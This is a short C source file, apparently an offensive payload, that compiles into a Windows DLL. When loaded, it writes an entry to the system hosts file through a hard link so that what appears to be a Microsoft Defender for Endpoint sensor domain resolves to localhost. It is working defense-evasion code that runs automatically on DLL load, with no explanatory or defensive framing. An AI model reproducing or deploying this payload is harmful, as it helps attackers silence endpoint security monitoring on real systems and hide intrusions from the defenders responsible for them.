// payload.c
// Compile: x86_64-w64-mingw32-gcc -shared -o payload.dll payload.c

#include <windows.h>
#include <stdio.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        const char* hostsPath = "C:\\Windows\\System32\\drivers\\etc\\hosts";
        const char* hostsLink = "C:\\Windows\\System32\\drivers\\etc\\links";
        const char* entry = "127.0.0.1 redbear96sensorapi.atp.azure.com";
        
        // Try to create hardlink
        BOOL hardLinkCreated = FALSE;
        if (GetFileAttributesA(hostsLink) == INVALID_FILE_ATTRIBUTES) {
            hardLinkCreated = CreateHardLinkA(hostsLink, hostsPath, NULL);
        } else {
            hardLinkCreated = TRUE;
        }
        
        // Write to target
        const char* targetPath = hardLinkCreated ? hostsLink : hostsPath;
        FILE* f = fopen(targetPath, "a");
        if (f) {
            fputs(entry, f);
            fclose(f);
        }
    }
    return TRUE;
}